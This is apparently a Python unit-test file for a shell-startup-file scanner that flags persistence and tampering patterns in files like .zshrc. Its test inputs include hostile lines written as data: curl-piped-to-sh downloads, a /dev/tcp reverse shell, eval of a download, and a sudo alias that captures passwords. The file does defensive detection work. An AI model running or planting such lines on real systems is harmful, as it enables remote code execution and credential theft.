import os
import tempfile
import unittest

import check_shell as cs
from check_shell import analyze_line, scan_file, shell_section


class FakeWritable:
    def __init__(self, paths=()):
        self.paths = set(paths)

    def __call__(self, path):
        return path in self.paths


class AnalyzeLineTests(unittest.TestCase):
    def assertFlag(self, line, flag):
        self.assertIn(flag, analyze_line(line), line)

    def assertNoFlag(self, line, flag):
        self.assertNotIn(flag, analyze_line(line), line)

    def assertClean(self, line):
        self.assertEqual(analyze_line(line), [], line)

    # --- positives ---
    def test_download_and_run(self):
        self.assertFlag("curl http://x/y | sh", cs.FLAG_DOWNLOAD_RUN)
        self.assertFlag("wget -qO- http://x | sudo bash", cs.FLAG_DOWNLOAD_RUN)

    def test_reverse_shell(self):
        self.assertFlag("bash -i >& /dev/tcp/10.0.0.1/9001 0>&1", cs.FLAG_REVERSE_SHELL)

    def test_decode_base64(self):
        self.assertFlag("echo aaa | base64 -d | sh", cs.FLAG_DECODE_RUN)

    def test_eval_variable(self):
        self.assertFlag('eval "$PAYLOAD"', cs.FLAG_DECODE_RUN)
        self.assertFlag("eval $x", cs.FLAG_DECODE_RUN)

    def test_eval_of_download(self):
        self.assertFlag("eval $(curl -s http://x)", cs.FLAG_DECODE_RUN)

    def test_override_alias(self):
        self.assertFlag("alias sudo='echo pw; sudo'", cs.FLAG_OVERRIDE)
        self.assertFlag("alias ssh='log-it; ssh'", cs.FLAG_OVERRIDE)

    def test_common_benign_alias_not_flagged(self):
        # Aliasing ls/grep for colour is normal; don't cry wolf.
        self.assertNoFlag("alias ls='ls -G'", cs.FLAG_OVERRIDE)
        self.assertNoFlag("alias grep='grep --color=auto'", cs.FLAG_OVERRIDE)

    def test_override_function(self):
        self.assertFlag("sudo() { echo pw; command sudo \"$@\"; }", cs.FLAG_OVERRIDE)

    def test_background(self):
        self.assertFlag("nohup /tmp/agent >/dev/null 2>&1 &", cs.FLAG_BACKGROUND)
        self.assertFlag("/Users/alice/.x &", cs.FLAG_BACKGROUND)

    def test_path_prepend_tmp(self):
        self.assertFlag('export PATH="/tmp:$PATH"', cs.FLAG_PATH)
        self.assertFlag("PATH=/Users/Shared/bin:$PATH", cs.FLAG_PATH)

    def test_path_prepend_relative(self):
        self.assertFlag("export PATH=.:$PATH", cs.FLAG_PATH)

    def test_other_path_vars_not_flagged(self):
        # PATH= must match the PATH variable, not MANPATH/PYTHONPATH/etc.
        self.assertNoFlag("export MANPATH=:$(manpath)", cs.FLAG_PATH)
        self.assertNoFlag("export MANPATH=:/usr/local/share/man", cs.FLAG_PATH)
        self.assertNoFlag("export PYTHONPATH=./src:$PYTHONPATH", cs.FLAG_PATH)
        self.assertNoFlag("export DYLD_LIBRARY_PATH=/tmp/x:$DYLD_LIBRARY_PATH", cs.FLAG_PATH)

    def test_zsh_array_path_prepend_flagged(self):
        # The idiomatic zsh way to change PATH is the lowercase `path` array.
        self.assertFlag("path=(/tmp $path)", cs.FLAG_PATH)
        self.assertFlag("path=(/Users/Shared/bin $path)", cs.FLAG_PATH)

    def test_zsh_array_path_append_not_flagged(self):
        self.assertNoFlag("path+=(/opt/homebrew/bin)", cs.FLAG_PATH)
        self.assertNoFlag("path=($path /opt/homebrew/bin)", cs.FLAG_PATH)

    def test_source_from_tmp(self):
        self.assertFlag(". /tmp/x.sh", cs.FLAG_SOURCE)
        self.assertFlag("source /Users/Shared/init.sh", cs.FLAG_SOURCE)

    # --- negatives (the false-positive guards) ---
    def test_path_helper_eval_not_flagged(self):
        self.assertClean("eval `/usr/libexec/path_helper -s`")
        self.assertClean('eval "$(/usr/libexec/path_helper -s)"')

    def test_normal_source_not_flagged(self):
        self.assertClean('. "$HOME/.local/bin/env"')
        self.assertClean("source ~/.config/shell/aliases")

    def test_plain_command_not_flagged(self):
        self.assertClean("export EDITOR=vim")
        self.assertClean("autoload -Uz compinit && compinit")

    def test_append_path_not_flagged(self):
        self.assertClean('export PATH="$PATH:/opt/homebrew/bin"')

    def test_double_ampersand_not_background(self):
        self.assertNoFlag("make && ./run", cs.FLAG_BACKGROUND)

    def test_comment_line_skipped(self):
        self.assertClean("# curl http://x | sh")
        self.assertClean("   # alias sudo='x'")

    def test_inline_marker_does_not_hide_pattern(self):
        self.assertFlag("alias x='curl http://x | sh'  # pershunt-lab",
                        cs.FLAG_DOWNLOAD_RUN)


class ScanFileTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = tmp.name

    def write(self, name, text):
        path = os.path.join(self.dir, name)
        with open(path, "w") as f:
            f.write(text)
        return path

    def test_missing_file_yields_nothing(self):
        self.assertEqual(
            scan_file(os.path.join(self.dir, "nope"), "user", "interactive",
                      writable=FakeWritable()), [])

    def test_unreadable_file_continues(self):
        # A directory where a file is expected: open() raises, we report it.
        subdir = os.path.join(self.dir, "adir")
        os.mkdir(subdir)
        findings = scan_file(subdir, "user", "interactive", writable=FakeWritable())
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].flags, [cs.FLAG_UNREADABLE])
        self.assertTrue(findings[0].error)

    def test_per_line_finding_fields(self):
        path = self.write(".zshrc", "export EDITOR=vim\nalias sudo='sudo'\n")
        findings = scan_file(path, "user", "interactive shells", writable=FakeWritable())
        self.assertEqual(len(findings), 1)
        f = findings[0]
        self.assertEqual(f.name, path + ":2")
        self.assertEqual(f.detail, "alias sudo='sudo'")
        self.assertEqual(f.trigger, "interactive shells")
        self.assertEqual(f.runs_as, "user")
        self.assertIn(cs.FLAG_OVERRIDE, f.flags)

    def test_writable_file_adds_file_finding(self):
        path = self.write(".zshrc", "export EDITOR=vim\n")
        findings = scan_file(path, "user", "interactive", writable=FakeWritable([path]))
        writable = [f for f in findings if cs.FLAG_WRITABLE_OTHERS in f.flags]
        self.assertEqual(len(writable), 1)
        self.assertEqual(writable[0].detail, "")  # a file-level finding, no line

    def test_blank_and_comment_lines_skipped(self):
        path = self.write(".zshrc", "\n\n# alias sudo='x'\n\n")
        self.assertEqual(scan_file(path, "user", "x", writable=FakeWritable()), [])


class SourcedFileTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = tmp.name

    def write(self, name, text):
        path = os.path.join(self.home, name)
        with open(path, "w") as f:
            f.write(text)
        return path

    def fingerprinted(self):
        return [e["path"] for e in shell_section(self.home).files
                if e["path"].startswith(self.home)]

    def test_fingerprints_a_sourced_file(self):
        extra = self.write("extra.zsh", "true\n")
        rc = self.write(".zshrc", "source ~/extra.zsh\n")
        self.assertEqual(self.fingerprinted(), [rc, extra])

    def test_understands_the_usual_forms(self):
        names = ["a", "b", "c", "d", "e f"]
        paths = [self.write(n, "true\n") for n in names]
        rc = self.write(".zshrc", "\n".join([
            ". $HOME/a",
            "[ -f ~/b ] && source ~/b",
            "if true; then . ${HOME}/c; fi",
            "source %s  # comment" % os.path.join(self.home, "d"),
            'source "$HOME/e f"',
        ]))
        self.assertEqual(self.fingerprinted(), [rc] + paths)

    def test_lists_a_sourced_file_that_is_not_there_yet(self):
        rc = self.write(".zshrc", "[ -f ~/.zshrc.local ] && source ~/.zshrc.local\n")
        later = os.path.join(self.home, ".zshrc.local")
        entries = {e["path"]: e["fingerprint"] for e in shell_section(self.home).files}
        self.assertEqual(entries[later], "missing")
        self.assertIn(rc, entries)

    def test_reads_the_other_ways_of_writing_it(self):
        x = self.write("x", "true\n")
        spaced = os.path.join(self.home, "my dir")
        for line, want in [
                ('. "$HOME"/x', x), ("\\. ~/x", x), ("builtin source ~/x", x),
                ("command . ~/x", x), ("(source ~/x)", x), ("if source ~/x; then", x),
                ("*) source ~/x ;;", x), ("! source ~/x", x), ("source -- ~/x", x),
                ('echo " #"; source ~/x', x), ("source ~/x>/dev/null", x),
                ("source ~/my\\ dir", spaced)]:
            self.assertEqual(cs.sourced_in(line, self.home), [want], line)

    def test_an_unbalanced_quote_or_huge_line_is_skipped(self):
        self.assertEqual(cs.sourced_in('source "~/x', self.home), [])
        self.assertEqual(cs.sourced_in("source ~/x " + "a" * 100000, self.home), [])

    def test_ignores_what_it_cannot_resolve(self):
        self.write("a", "true\n")
        rc = self.write(".zshrc", "\n".join([
            "# source ~/a", "source $ZSH/oh-my-zsh.sh", "source a",
            'echo "please source ~/a"', "source <(kubectl completion zsh)"]))
        self.assertEqual(self.fingerprinted(), [rc])

    def test_follows_one_level_and_lists_each_file_once(self):
        self.write("deeper", "true\n")
        first = self.write("first", "source ~/deeper\n")
        rc = self.write(".zshrc", "source ~/first\nsource ~/first\nsource ~/.zshrc\n")
        self.assertEqual(self.fingerprinted(), [rc, first])


class ShellSectionTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = tmp.name

    def test_section_identity(self):
        s = shell_section(self.home)
        self.assertEqual(s.key, "shell")
        self.assertEqual(s.title, "Shell startup files")
        self.assertTrue(s.explanation)
        self.assertIn("zsh", s.explanation.lower() + " ")

    def test_section_scans_home(self):
        with open(os.path.join(self.home, ".zshrc"), "w") as f:
            f.write("alias ssh='ssh -v'\n")
        s = shell_section(self.home)
        names = [f.name for f in s.findings]
        self.assertTrue(any(".zshrc:1" in n for n in names), names)


if __name__ == "__main__":
    unittest.main()
